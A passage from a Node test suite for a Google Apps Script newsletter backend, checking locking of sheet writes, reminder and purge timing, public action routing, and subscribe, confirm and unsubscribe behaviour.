/**
 * newsletter.gs: the actions anyone can reach, and what happens when two
 * executions touch the subscriber sheet at once. The script runs in Google's
 * Apps Script runtime, so it is loaded into a Node VM with a fake of the
 * services it uses. The fake holds the handlers to the rules that keep row
 * numbers honest:
 *   - a sheet write needs the script lock, and a read of the sheet made since
 *     the lock was taken (a row number found before the lock is stale);
 *   - writes are flushed before the lock is released;
 *   - no mail goes out while the lock is held.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import vm from 'node:vm';

const SOURCE = fs.readFileSync('scripts/newsletter.gs', 'utf8');
const HEADERS = ['email', 'status', 'source', 'created_at', 'confirmed_at', 'unsubscribed_at', 'confirm_token', 'unsub_token', 'reminder_sent_at'];
const SECRET = 'a'.repeat(64);
const DAY = 24 * 60 * 60 * 1000;
// 10:00 in Prague: inside the 9:00 to 11:59 reminder window.
const NOW = Date.parse('2026-11-10T09:00:00Z');
const tok = (c) => c.repeat(64);

const row = (email, status, ageDays, { confirm = '', unsub = '', reminded = '', left = '' } = {}) =>
  [email, status, '/blog/', new Date(NOW - ageDays * DAY), '', left, confirm, unsub, reminded];
const NONE_PURGED = { unsubscribed: 0, bounced: 0 };

/** Loads the script over `dataRows`; returns the VM context plus what the fakes recorded. */
function load(dataRows = []) {
  const rows = [HEADERS.slice(), ...dataRows.map((r) => r.slice())];
  const props = { SHEET_ID: 'sheet', SHEET_NAME: 'tab', FROM_EMAIL: 'updates@nidhi.today', HMAC_SECRET: SECRET };
  const rec = { rows, props, mails: [], locked: false, lockTakes: 0, onSend: null, uuid: 0, readInLock: false, dirty: false, refuseLock: false, triggers: ['handleRemindPending'] };

  const mustHoldLock = (what) => {
    if (!rec.locked) throw new Error(`${what} without the script lock`);
    if (!rec.readInLock) throw new Error(`${what} with no read of the sheet since the lock was taken`);
    rec.dirty = true;
  };
  const read = (value) => { rec.readInLock = true; return value; };
  const sheet = {
    getLastRow: () => read(rows.length),
    getLastColumn: () => HEADERS.length,
    getName: () => 'tab',
    appendRow: (values) => { mustHoldLock('appendRow'); rows.push(values.concat(Array(HEADERS.length).fill('')).slice(0, HEADERS.length)); },
    deleteRow: (n) => { mustHoldLock('deleteRow'); rows.splice(n - 1, 1); },
    getRange: (r, c, nr = 1, nc = 1) => ({
      getValues: () => read(rows.slice(r - 1, r - 1 + nr).map((x) => x.slice(c - 1, c - 1 + nc))),
      getValue: () => read(rows[r - 1][c - 1]),
      setValue: (v) => { mustHoldLock('setValue'); rows[r - 1][c - 1] = v; },
      setValues: (vs) => {
        mustHoldLock('setValues');
        vs.forEach((line, i) => line.forEach((v, j) => { rows[r - 1 + i][c - 1 + j] = v; }));
      },
    }),
  };

  const signed = (bytes) => [...bytes].map((b) => (b > 127 ? b - 256 : b));
  const html = () => ({ setXFrameOptionsMode() { return this; } });
  const ctx = {
    console: { error() {}, log() {}, warn() {} },
    Date: class extends Date {
      constructor(...a) { if (a.length) super(...a); else super(NOW); }
      static now() { return NOW; }
    },
    Utilities: {
      DigestAlgorithm: { SHA_256: 1 },
      Charset: { UTF_8: 1 },
      computeDigest: (_a, s) => signed(crypto.createHash('sha256').update(s).digest()),
      computeHmacSha256Signature: (data, secret) => signed(crypto.createHmac('sha256', secret).update(data).digest()),
      getUuid: () => crypto.createHash('md5').update(String(rec.uuid++)).digest('hex'),
      // The hour in the zone asked for, as Apps Script gives it; a date otherwise.
      formatDate: (d, tz, fmt) => (fmt === 'H'
        ? String(Number(new Intl.DateTimeFormat('en-GB', { timeZone: tz, hour: 'numeric', hourCycle: 'h23' }).format(d)))
        : d.toISOString().slice(0, 10)),
      base64EncodeWebSafe: (s) => Buffer.from(s, 'utf8').toString('base64url'),
      base64Encode: (s) => Buffer.from(s, 'utf8').toString('base64'),
    },
    ContentService: { MimeType: { JSON: 1 }, createTextOutput: (s) => ({ s, setMimeType() { return this; } }) },
    HtmlService: { XFrameOptionsMode: { ALLOWALL: 1 }, createHtmlOutput: (s) => ({ html: s, ...html() }) },
    SpreadsheetApp: {
      openById: () => ({ getSheetByName: () => sheet, getSheets: () => [sheet] }),
      flush: () => { rec.dirty = false; },
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (k) => (k in props ? props[k] : null),
        setProperty: (k, v) => { props[k] = String(v); },
        setProperties: (o) => { for (const k of Object.keys(o)) props[k] = String(o[k]); },
        deleteProperty: (k) => { delete props[k]; },
        getProperties: () => ({ ...props }),
      }),
    },
    ScriptApp: {
      getService: () => ({ getUrl: () => 'https://example.invalid/exec' }),
      // rec.triggers holds the handler name of each installed trigger.
      getProjectTriggers: () => rec.triggers.map((name) => ({ name, getHandlerFunction: () => name })),
      deleteTrigger: (t) => { rec.triggers.splice(rec.triggers.indexOf(t.name), 1); },
      newTrigger: (name) => {
        const b = { timeBased: () => b, everyHours: (n) => { b.hours = n; return b; }, create: () => { rec.triggers.push(name); rec.triggerHours = b.hours; } };
        return b;
      },
    },
    LockService: {
      getScriptLock: () => ({
        // Like the real tryLock, false when the wait runs out (refuseLock
        // true). refuseLock 'quietly' answers true without the lock, so the
        // handlers' own hasLock check is tested too.
        tryLock: () => {
          if (rec.refuseLock === 'quietly') return true;
          if (rec.refuseLock) return false;
          if (rec.locked) throw new Error('lock taken twice');
          rec.locked = true;
          rec.readInLock = false;
          rec.lockTakes++;
          return true;
        },
        hasLock: () => rec.locked,
        releaseLock: () => {
          if (rec.dirty) throw new Error('lock released before the sheet writes were flushed');
          rec.locked = false;
        },
      }),
    },
    Gmail: {
      Users: {
        Messages: {
          send: ({ raw }) => {
            if (rec.locked) throw new Error('mail sent while holding the script lock');
            const mime = Buffer.from(raw, 'base64url').toString('utf8');
            const to = /^To: (.*)$/m.exec(mime)[1].trim();
            if (rec.onSend) rec.onSend(to, mime);
            rec.mails.push(to);
          },
        },
        Settings: { SendAs: { list: () => ({ sendAs: [{ sendAsEmail: 'updates@nidhi.today', verificationStatus: 'accepted' }] }) } },
        getProfile: () => ({ emailAddress: 'updates@nidhi.today' }),
      },
    },
    GmailApp: { search: () => [], getAliases: () => ['updates@nidhi.today'] },
    Session: { getEffectiveUser: () => ({ getEmail: () => 'updates@nidhi.today' }) },
    MailApp: {
      getRemainingDailyQuota: () => 500,
      sendEmail: (...args) => rec.notices.push({ args, locked: rec.locked, readerMails: rec.mails.slice() }),
    },
    UrlFetchApp: { fetch: () => ({}) },
  };
  vm.createContext(ctx);
  vm.runInContext(SOURCE, ctx);
  rec.notices = [];
  ctx.rec = rec;
  return ctx;
}

const req = (fields, body = '') => ({ parameter: fields, postData: { contents: body } });
const json = (out) => JSON.parse(out.s);
const emails = (ctx) => ctx.rec.rows.slice(1).map((r) => r[0]);
const find = (ctx, email) => ctx.rec.rows.find((r) => r[0] === email);
const sign = (data) => crypto.createHmac('sha256', SECRET).update(data).digest('hex');

describe('newsletter.gs: no public reminder test', () => {
  const pending = [row('p@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })];

  for (const [name, call] of [['POST', 'doPost'], ['GET', 'doGet']]) {
    it(`${name} action=test_remind sends nothing and says nothing about the address`, () => {
      const ctx = load(pending);
      const known = ctx[call](req({ action: 'test_remind', email: 'p@x.io' }));
      const unknown = ctx[call](req({ action: 'test_remind', email: 'nobody@x.io' }));
      assert.deepEqual(ctx.rec.mails, []);
      assert.deepEqual(known.s ?? known.html, unknown.s ?? unknown.html);
      if (name === 'POST') assert.deepEqual(json(known), { ok: false, error: 'unknown_action' });
    });
  }

  it('routes only the actions that are meant to be public', () => {
    const actions = [...SOURCE.matchAll(/if \(action === '([a-z_]+)'\)/g)].map((m) => m[1]);
    assert.deepEqual([...new Set(actions)].sort(), [
      'confirm', 'count', 'health', 'scan_bounces', 'send_post', 'subscribe', 'unsubscribe',
    ]);
  });

  it('the reminder and deletion job cannot be started from the web', () => {
    const ctx = load([row('due@x.io', 'pending', 4, { confirm: tok('1') }), row('gone@x.io', 'unsubscribed', 90, { left: new Date(NOW - 40 * DAY) })]);
    assert.deepEqual(json(ctx.doPost(req({ action: 'remind_pending' }))), { ok: false, error: 'unknown_action' });
    assert.match(ctx.doGet(req({ action: 'remind_pending' })).html, /Nothing here/);
    assert.deepEqual(ctx.rec.mails, []);
    assert.equal(ctx.rec.rows.length, 3);
  });

  it('the editor-only test still sends one reminder to a pending address', () => {
    const ctx = load(pending);
    ctx.rec.props.TEST_REMIND_EMAIL = 'P@x.io ';
    ctx.testRemindFromEditor();
    assert.deepEqual(ctx.rec.mails, ['p@x.io']);
    assert.equal(find(ctx, 'p@x.io')[8], '', 'reminder_sent_at is left alone');
    ctx.rec.props.TEST_REMIND_EMAIL = 'nobody@x.io';
    assert.throws(() => ctx.testRemindFromEditor());
    assert.equal(ctx.rec.locked, false, 'the lock is given back when the lookup fails');
  });
});

describe('newsletter.gs: sheet writes hold the lock', () => {
  it('subscribe appends a new address once, under the lock, and mails outside it', () => {
    const ctx = load();
    assert.deepEqual(json(ctx.doPost(req({ action: 'subscribe', email: 'New@x.io', source: '/blog/' }))), { ok: true });
    assert.deepEqual(emails(ctx), ['new@x.io']);
    assert.deepEqual(ctx.rec.mails, ['new@x.io']);
    assert.equal(ctx.rec.lockTakes, 1);
  });

  for (const refuse of [true, 'quietly']) {
    it(`a request that cannot take the lock (${refuse === true ? 'timed out' : 'no lock held'}) answers locked and touches nothing (#444)`, () => {
      const ctx = load([row('a@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
      const before = JSON.stringify(ctx.rec.rows);
      ctx.rec.refuseLock = refuse;
      assert.deepEqual(json(ctx.doPost(req({ action: 'subscribe', email: 'new@x.io' }))), { ok: false, error: 'locked' });
      assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('2') }))), { ok: false, error: 'locked' });
      assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('1') }))), { ok: false, error: 'locked' });
      assert.throws(() => ctx.handleRemindPending(), /script lock/);
      assert.equal(JSON.stringify(ctx.rec.rows), before);
      assert.deepEqual(ctx.rec.mails, []);
    });
  }

  it('a second subscribe for the same address reuses the row', () => {
    const ctx = load([row('old@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    assert.deepEqual(json(ctx.doPost(req({ action: 'subscribe', email: 'old@x.io' }))), { ok: true });
    assert.deepEqual(emails(ctx), ['old@x.io']);
    assert.equal(find(ctx, 'old@x.io')[6], tok('1'), 'the link in the first mail still works');
    assert.equal(find(ctx, 'old@x.io')[7], tok('2'));
    assert.deepEqual(ctx.rec.mails, ['old@x.io']);
  });

  it('subscribe for a confirmed address changes nothing and sends nothing', () => {
    const ctx = load([row('c@x.io', 'confirmed', 30, { unsub: tok('2') })]);
    const before = JSON.stringify(ctx.rec.rows);
    assert.deepEqual(json(ctx.doPost(req({ action: 'subscribe', email: 'c@x.io' }))), { ok: true });
    assert.equal(JSON.stringify(ctx.rec.rows), before);
    assert.deepEqual(ctx.rec.mails, []);
  });

  it('confirm and unsubscribe write to the row their token names', () => {
    const ctx = load([
      row('a@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') }),
      row('b@x.io', 'pending', 1, { confirm: tok('3'), unsub: tok('4') }),
    ]);
    // From the /confirm/ page: a JSON answer the page reads (#342).
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('3') }))), { ok: true });
    assert.equal(find(ctx, 'a@x.io')[1], 'pending');
    assert.equal(find(ctx, 'b@x.io')[1], 'confirmed');
    assert.deepEqual(ctx.rec.mails, ['b@x.io'], 'welcome mail');
    // A second confirm (the first reply was lost) answers yes and does nothing.
    const confirmed = JSON.stringify(find(ctx, 'b@x.io'));
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('3') }))), { ok: true });
    assert.equal(JSON.stringify(find(ctx, 'b@x.io')), confirmed);
    assert.deepEqual(ctx.rec.mails, ['b@x.io'], 'no second welcome mail');
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('8') }))), { ok: false, error: 'invalid_token' });

    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('4') }))), { ok: true });
    assert.equal(find(ctx, 'b@x.io')[1], 'unsubscribed');
    assert.equal(find(ctx, 'b@x.io')[6], '', 'unsubscribing clears the confirmation link');
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('3') }))), { ok: false, error: 'invalid_token' });
    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('9') }))), { ok: false, error: 'invalid_token' });
  });
});

describe('newsletter.gs: reminder run', () => {
  const sheet = () => [
    row('old1@x.io', 'pending', 8, { confirm: tok('1') }),
    row('keep@x.io', 'confirmed', 40, { unsub: tok('2') }),
    row('due1@x.io', 'pending', 4, { confirm: tok('3') }),
    row('fresh@x.io', 'pending', 1, { confirm: tok('4') }),
    row('old2@x.io', 'pending', 9, { confirm: tok('5') }),
    row('due2@x.io', 'pending', 5, { confirm: tok('6') }),
    row('done@x.io', 'pending', 5, { confirm: tok('7'), reminded: new Date(NOW - DAY) }),
  ];

  it('reminds the due rows once, deletes the expired ones and nobody else', () => {
    const ctx = load(sheet());
    const out = json(ctx.handleRemindPending());
    assert.deepEqual(out, { ok: true, reminded: 2, deleted: 2, prague_hour: 10, purged: NONE_PURGED });
    assert.deepEqual(ctx.rec.mails, ['due1@x.io', 'due2@x.io']);
    assert.deepEqual(emails(ctx), ['keep@x.io', 'due1@x.io', 'fresh@x.io', 'due2@x.io', 'done@x.io']);
    assert.ok(find(ctx, 'due1@x.io')[8] && find(ctx, 'due2@x.io')[8]);
    assert.equal(find(ctx, 'fresh@x.io')[8], '');

    // A second run straight after finds nothing left to do.
    assert.deepEqual(json(ctx.handleRemindPending()), { ok: true, reminded: 0, deleted: 0, prague_hour: 10, purged: NONE_PURGED });
    assert.deepEqual(ctx.rec.mails, ['due1@x.io', 'due2@x.io']);
  });

  it('a run that starts while another is sending does not mail or delete again', () => {
    const ctx = load(sheet());
    let inner;
    let started = false;
    ctx.rec.onSend = () => {
      if (started) return;
      started = true;
      inner = json(ctx.handleRemindPending());
    };
    const outer = json(ctx.handleRemindPending());
    // The second run found the first reader claimed and took the other one;
    // the first run then found that one claimed. One mail each, in total.
    assert.deepEqual(inner, { ok: true, reminded: 1, deleted: 0, prague_hour: 10, purged: NONE_PURGED });
    assert.deepEqual(outer, { ok: true, reminded: 1, deleted: 2, prague_hour: 10, purged: NONE_PURGED });
    assert.deepEqual(ctx.rec.mails.slice().sort(), ['due1@x.io', 'due2@x.io']);
    assert.deepEqual(emails(ctx), ['keep@x.io', 'due1@x.io', 'fresh@x.io', 'due2@x.io', 'done@x.io']);
  });

  it('rows that move while mail is going out are not written to by number', () => {
    const ctx = load(sheet());
    // While the first reminder is being sent, the reader above confirms and
    // a new reader subscribes: every later row number is now different.
    ctx.rec.onSend = (to) => {
      if (to !== 'due1@x.io') return;
      ctx.rec.onSend = null;
      ctx.doPost(req({ action: 'unsubscribe', t: tok('2') }));
      ctx.rec.rows.splice(1, 1); // the owner deletes a row by hand
      ctx.doPost(req({ action: 'subscribe', email: 'late@x.io' }));
    };
    ctx.handleRemindPending();
    assert.deepEqual(emails(ctx), ['due1@x.io', 'fresh@x.io', 'due2@x.io', 'done@x.io', 'late@x.io']);
    assert.equal(find(ctx, 'fresh@x.io')[8], '');
    assert.equal(find(ctx, 'late@x.io')[1], 'pending');
    assert.equal(find(ctx, 'late@x.io')[8], '');
  });

  it('a reminder that fails to send is tried again next run, unless the reader moved on', () => {
    const ctx = load(sheet());
    ctx.rec.onSend = (to) => { if (to === 'due1@x.io') throw new Error('gmail down'); };
    assert.equal(json(ctx.handleRemindPending()).reminded, 1);
    assert.equal(find(ctx, 'due1@x.io')[8], '', 'claim given back');
    ctx.rec.onSend = null;
    assert.equal(json(ctx.handleRemindPending()).reminded, 1);
    assert.deepEqual(ctx.rec.mails, ['due2@x.io', 'due1@x.io']);

    const again = load(sheet());
    again.rec.onSend = (to) => {
      if (to !== 'due1@x.io') return;
      again.rec.onSend = null;
      again.doPost(req({ action: 'confirm', t: tok('3') }));
      throw new Error('gmail down');
    };
    again.handleRemindPending();
    assert.equal(find(again, 'due1@x.io')[1], 'confirmed');
    assert.ok(find(again, 'due1@x.io')[8], 'a confirmed row is left as it is');
  });

  it('claims one reader at a time, so a run that is cut off loses no one else', () => {
    const ctx = load(sheet());
    const stamped = [];
    ctx.rec.onSend = () => {
      stamped.push(ctx.rec.rows.slice(1).filter((r) => r[1] === 'pending' && r[8]).map((r) => r[0]));
    };
    ctx.handleRemindPending();
    // When the first mail went out, the second reader had not been claimed.
    assert.deepEqual(stamped, [['due1@x.io', 'done@x.io'], ['due1@x.io', 'due2@x.io', 'done@x.io']]);
  });

  it('stops taking readers when its time is up and leaves them for the next run', () => {
    const ctx = load(sheet());
    let clock = NOW;
    ctx.Date.now = () => clock;
    ctx.rec.onSend = () => { clock += 5 * 60 * 1000; };
    const out = json(ctx.handleRemindPending());
    assert.deepEqual([out.reminded, out.left_for_next_run], [1, 1]);
    assert.equal(find(ctx, 'due2@x.io')[8], '', 'still due');
    ctx.rec.onSend = null;
    clock = NOW;
    assert.equal(json(ctx.handleRemindPending()).reminded, 1);
    assert.deepEqual(ctx.rec.mails, ['due1@x.io', 'due2@x.io']);
  });

  it('reminds a due row whose address also sits on an earlier row', () => {
    // An older sheet can hold one address twice (two subscribes that raced).
    const ctx = load([
      row('twice@x.io', 'confirmed', 40, { unsub: tok('1') }),
      row('twice@x.io', 'pending', 4, { confirm: tok('2') }),
      row('again@x.io', 'pending', 5, { confirm: tok('3'), reminded: new Date(NOW - DAY) }),
      row('again@x.io', 'pending', 4, { confirm: tok('4') }),
    ]);
    assert.equal(json(ctx.handleRemindPending()).reminded, 2);
    assert.deepEqual(ctx.rec.mails, ['twice@x.io', 'again@x.io']);
    assert.equal(ctx.rec.rows[1][8], '', 'the confirmed row is not stamped');
    assert.ok(ctx.rec.rows[2][8] && ctx.rec.rows[4][8], 'the due rows are');
  });

  it('sends reminders only between 9:00 and 11:59 in Prague, as the privacy notice says', () => {
    for (const [hour, runs] of [[0, false], [8, false], [9, true], [10, true], [11, true], [12, false], [13, false], [23, false]]) {
      const ctx = load(sheet());
      ctx.asked = [];
      vm.runInContext(`Utilities.formatDate = function (d, tz, fmt) { if (fmt === 'H') asked.push(tz); return fmt === 'H' ? '${hour}' : '2026-11-10'; };`, ctx);
      const out = json(ctx.handleRemindPending());
      assert.deepEqual([...ctx.asked], ['Europe/Prague'], 'the hour is read in Prague time');
      if (runs) {
        assert.deepEqual(out, { ok: true, reminded: 2, deleted: 2, prague_hour: hour, purged: NONE_PURGED });
      } else {
        assert.deepEqual(out, { ok: true, skipped: 'outside_window', prague_hour: hour, purged: NONE_PURGED });
        assert.deepEqual(ctx.rec.mails, []);
        assert.equal(ctx.rec.rows.length, 8, 'no pending row is touched outside the hours');
      }
    }
  });

  it('the hours hold in summer and in winter', () => {
    // The fake clock gives the real hour in the zone asked for.
    const hourAt = (iso) => {
      const ctx = load([]);
      return vm.runInContext(`parseInt(Utilities.formatDate(new Date('${iso}'), 'Europe/Prague', 'H'), 10)`, ctx);
    };
    assert.equal(hourAt('2026-01-15T08:00:00Z'), 9, 'winter: UTC+1');
    assert.equal(hourAt('2026-07-15T07:00:00Z'), 9, 'summer: UTC+2');
    assert.equal(hourAt('2026-07-15T10:00:00Z'), 12, 'summer noon is outside');
  });
});

describe('newsletter.gs: rows the privacy notice says are removed', () => {
  const ago = (days) => new Date(NOW - days * DAY);
  const sheet = () => [
    row('reader@x.io', 'confirmed', 100, { unsub: tok('1') }),
    row('left-long-ago@x.io', 'unsubscribed', 90, { unsub: tok('2'), left: ago(31) }),
    row('left-recently@x.io', 'unsubscribed', 90, { unsub: tok('3'), left: ago(29) }),
    row('bounced-last-week@x.io', 'bounced', 50, { unsub: tok('4'), left: ago(8) }),
    row('bounced-yesterday@x.io', 'bounced', 50, { unsub: tok('5'), left: ago(1) }),
    row('left-undated@x.io', 'unsubscribed', 90, { unsub: tok('6') }),
    row('waiting@x.io', 'pending', 1, { confirm: tok('7'), unsub: tok('8') }),
    row('left-on-the-day@x.io', 'unsubscribed', 90, { unsub: tok('9'), left: ago(30) }),
  ];

  it('deletes an unsubscribed row after 30 days and a bounced row after a week, and nobody else', () => {
    const ctx = load(sheet());
    const out = json(ctx.handleRemindPending());
    assert.deepEqual(out.purged, { unsubscribed: 2, bounced: 1 });
    assert.deepEqual(emails(ctx), ['reader@x.io', 'left-recently@x.io', 'bounced-yesterday@x.io', 'left-undated@x.io', 'waiting@x.io']);
    assert.deepEqual(ctx.rec.mails, [], 'nobody is mailed about it');
    // Straight after, nothing is left to delete.
    assert.deepEqual(json(ctx.handleRemindPending()).purged, NONE_PURGED);
    assert.equal(ctx.rec.rows.length, 6);
  });

  it('runs at any hour, since it sends nothing', () => {
    const ctx = load(sheet());
    vm.runInContext("Utilities.formatDate = function () { return '3'; };", ctx);
    const out = json(ctx.handleRemindPending());
    assert.equal(out.skipped, 'outside_window');
    assert.deepEqual(out.purged, { unsubscribed: 2, bounced: 1 });
    assert.equal(ctx.rec.rows.length, 6);
  });

  it('keeps a row whose date cannot be read, and says so without naming it', () => {
    const ctx = load([
      row('left-undated@x.io', 'unsubscribed', 90, { unsub: tok('1') }),
      row('bounced-undated@x.io', 'bounced', 90, { unsub: tok('2'), left: 'not a date' }),
    ]);
    const logged = [];
    ctx.console.error = (m) => logged.push(String(m));
    ctx.console.log = (m) => logged.push(String(m));
    assert.deepEqual(json(ctx.handleRemindPending()).purged, NONE_PURGED);
    assert.equal(ctx.rec.rows.length, 3);
    assert.equal(logged.length, 1);
    assert.match(logged[0], /2 unsubscribed or bounced row\(s\) have no readable date and were kept/);
    assert.doesNotMatch(logged.join(' '), /@x\.io/);
  });

  it('the log of a purge gives counts and no address', () => {
    const ctx = load(sheet());
    const logged = [];
    ctx.console.error = (m) => logged.push(String(m));
    ctx.console.log = (m) => logged.push(String(m));
    ctx.handleRemindPending();
    assert.ok(logged.some((line) => /deleted 2 unsubscribed row\(s\) past 30 days and 1 bounced row\(s\) past a week/.test(line)));
    assert.doesNotMatch(logged.join(' '), /@x\.io/);
  });

  it('a reader who unsubscribed and signs up again within the 30 days is not deleted as unsubscribed', () => {
    const ctx = load([row('back@x.io', 'unsubscribed', 90, { unsub: tok('1'), left: ago(29) })]);
    ctx.doPost(req({ action: 'subscribe', email: 'back@x.io' }));
    assert.equal(find(ctx, 'back@x.io')[1], 'pending');
    assert.deepEqual(json(ctx.handleRemindPending()).purged, NONE_PURGED);
    assert.deepEqual(emails(ctx), ['back@x.io']);
  });
});

describe('newsletter.gs: subscriber states', () => {
  const sub = (ctx, email) => json(ctx.doPost(req({ action: 'subscribe', email })));

  for (const method of ['doGet', 'doPost']) {
    it(`sends a fixed notice after the first ${method} confirmation and welcome, even across retries`, () => {
      const ctx = load();
      const email = 'reader@example.org';
      sub(ctx, email);
      ctx.doPost(req({ action: 'confirm', t: tok('9') }));
      assert.deepEqual(ctx.rec.notices, []);
      const confirm = req({ action: 'confirm', t: find(ctx, email)[6], to: email, test: true });
      ctx[method](confirm);
      assert.deepEqual(json(ctx.doPost(confirm)), { ok: true });
      assert.match(ctx.doGet(confirm).html, /subscription-confirmed/);
      assert.deepEqual(ctx.rec.notices, [{
        args: ['updates@nidhi.today', 'New newsletter signup', 'Someone confirmed a newsletter subscription.\n\nConfirmed newsletter subscribers: 1'],
        locked: false, readerMails: [email, email],
      }]);
    });
  }

  it('counts unique confirmed readers after a real unsubscribe, once across GET and one-click retries', () => {
    const ctx = load([
      row('leaving@x.io', 'confirmed', 1, { unsub: tok('1') }),
      row('staying@x.io', 'confirmed', 1, { unsub: tok('2') }),
      row(' STAYING@x.io ', 'confirmed', 1, { unsub: tok('3') }),
      row('pending@x.io', 'pending', 1, { unsub: tok('4') }),
      row('bounced@x.io', 'bounced', 1, { unsub: tok('5') }),
      row('invalid', 'confirmed', 1, { unsub: tok('6') }),
    ]);
    const leave = (id) => req({ action: 'unsubscribe', t: tok(id) }, 'List-Unsubscribe=One-Click');
    assert.match(ctx.doGet(leave('1')).html, /unsubscribe/);
    assert.equal(json(ctx.doPost(leave('9'))).error, 'invalid_token');
    for (const id of ['4', '5']) assert.deepEqual(json(ctx.doPost(leave(id))), { ok: true });
    assert.deepEqual(ctx.rec.notices, []);
    for (let i = 0; i < 2; i++) assert.deepEqual(json(ctx.doPost(leave('1'))), { ok: true });
    assert.deepEqual(ctx.rec.notices, [{
      args: ['updates@nidhi.today', 'Newsletter unsubscribe', 'Someone unsubscribed from the newsletter.\n\nConfirmed newsletter subscribers: 1'],
      locked: false, readerMails: [],
    }]);
  });

  it('distinguishes an empty list from a failed count without affecting unsubscribe', () => {
    for (const failure of [false, true]) {
      const ctx = load([row('last@x.io', 'confirmed', 1, { unsub: tok('1') })]);
      const original = ctx.ownerListTotal_;
      const locks = [];
      ctx.ownerListTotal_ = () => {
        locks.push(ctx.rec.locked);
        if (failure) throw new Error('last@x.io');
        return original();
      };
      assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('1') }))), { ok: true });
      assert.equal(find(ctx, 'last@x.io')[1], 'unsubscribed');
      assert.deepEqual(locks, [false]);
      assert.equal(ctx.rec.notices[0].args[2], 'Someone unsubscribed from the newsletter.\n\nConfirmed newsletter subscribers: ' + (failure ? 'unavailable' : '0'));
    }
  });

  it('confirms, welcomes and records the existing event even when owner mail fails', () => {
    const ctx = load([row('reader@example.org', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    const logs = [];
    const events = [];
    ctx.rec.props.POSTHOG_API_KEY = 'phc_test_key';
    ctx.console.warn = (...args) => logs.push(args);
    ctx.UrlFetchApp.fetch = (_, options) => events.push(JSON.parse(options.payload).event);
    ctx.MailApp.sendEmail = () => { throw new Error('updates@nidhi.today'); };
    const confirm = req({ action: 'confirm', t: tok('1') });
    assert.deepEqual(json(ctx.doPost(confirm)), { ok: true });
    assert.deepEqual(json(ctx.doPost(confirm)), { ok: true });
    assert.equal(find(ctx, 'reader@example.org')[1], 'confirmed');
    assert.deepEqual(ctx.rec.mails, ['reader@example.org']);
    assert.deepEqual(events, ['blog_subscribe_confirmed']);
    assert.deepEqual(logs, [['Signup notice could not be sent']]);
  });

  it('asking again while waiting sends the same link, keeps the sign-up date, and counts as the reminder', () => {
    const ctx = load([row('p@x.io', 'pending', 2, { confirm: tok('1'), unsub: tok('2') })]);
    const created = find(ctx, 'p@x.io')[3].getTime();
    let mime = '';
    ctx.rec.onSend = (_to, text) => { mime = text; };
    sub(ctx, 'p@x.io');
    assert.deepEqual(ctx.rec.mails, ['p@x.io']);
    // The mail's two parts are base64: read them back before looking for the link.
    const written = mime.split('\r\n\r\n').slice(1).map((part) => Buffer.from(part.split('\r\n--')[0].replace(/\s+/g, ''), 'base64').toString('utf8')).join('\n');
    assert.ok(written.includes(tok('1')), 'the mail carries the link the first one did');
    const after = find(ctx, 'p@x.io');
    assert.equal(after[3].getTime(), created, 'asking again does not put off the 7-day expiry');
    assert.deepEqual([after[6], after[7]], [tok('1'), tok('2')]);
    assert.ok(after[8], 'stamped as reminded');
    // A second request straight after: inside the wait, nothing sent.
    sub(ctx, 'p@x.io');
    assert.deepEqual(ctx.rec.mails, ['p@x.io']);
  });

  it('a row that keeps being asked for still expires 7 days after it was made', () => {
    const ctx = load([row('p@x.io', 'pending', 7.5, { confirm: tok('1'), unsub: tok('2'), reminded: new Date(NOW - DAY) })]);
    sub(ctx, 'p@x.io');
    const out = json(ctx.handleRemindPending());
    assert.equal(out.deleted, 1);
    assert.deepEqual(emails(ctx), []);
  });

  it('signing up again after unsubscribing keeps the unsubscribe link of every earlier mail', () => {
    for (const status of ['unsubscribed', 'bounced']) {
      const ctx = load([row('back@x.io', status, 60, { unsub: tok('2'), left: new Date(NOW - DAY) })]);
      sub(ctx, 'back@x.io');
      const after = find(ctx, 'back@x.io');
      assert.equal(after[1], 'pending', status);
      assert.equal(after[7], tok('2'), 'the old unsubscribe link still names this row');
      assert.match(after[6], /^[0-9a-f]{64}$/, 'a new confirmation link');
      assert.equal(after[5], '', 'the unsubscribe date is cleared');
      assert.equal(after[3].getTime(), NOW, 'the clock starts again');
      assert.deepEqual(ctx.rec.mails, ['back@x.io']);
    }
  });

  it('unsubscribing from the confirmation mail kills its confirmation link', () => {
    const ctx = load([row('p@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('2') }))), { ok: true });
    assert.deepEqual([find(ctx, 'p@x.io')[1], find(ctx, 'p@x.io')[6]], ['unsubscribed', '']);
    ctx.doGet(req({ action: 'confirm', t: tok('1') }));
    assert.equal(find(ctx, 'p@x.io')[1], 'unsubscribed');
    assert.deepEqual(ctx.rec.mails, [], 'no welcome mail');
  });

  it('a confirmation link confirms only a row that is waiting', () => {
    // Rows left from before an unsubscribe cleared the link. (A confirmed
    // row's own link answers yes and changes nothing: next test.)
    for (const status of ['unsubscribed', 'bounced']) {
      const ctx = load([row('x@x.io', status, 10, { confirm: tok('1'), unsub: tok('2'), left: new Date(NOW - DAY) })]);
      const before = JSON.stringify(ctx.rec.rows);
      const out = ctx.doGet(req({ action: 'confirm', t: tok('1') }));
      assert.equal(JSON.stringify(ctx.rec.rows), before, status);
      assert.deepEqual(ctx.rec.mails, []);
      assert.match(JSON.stringify(out), /subscription-invalid/);
    }
  });

  it('a confirmation link of a confirmed row confirms again without a change, a mail or an event', () => {
    const ctx = load([row('x@x.io', 'confirmed', 10, { confirm: tok('1'), unsub: tok('2') })]);
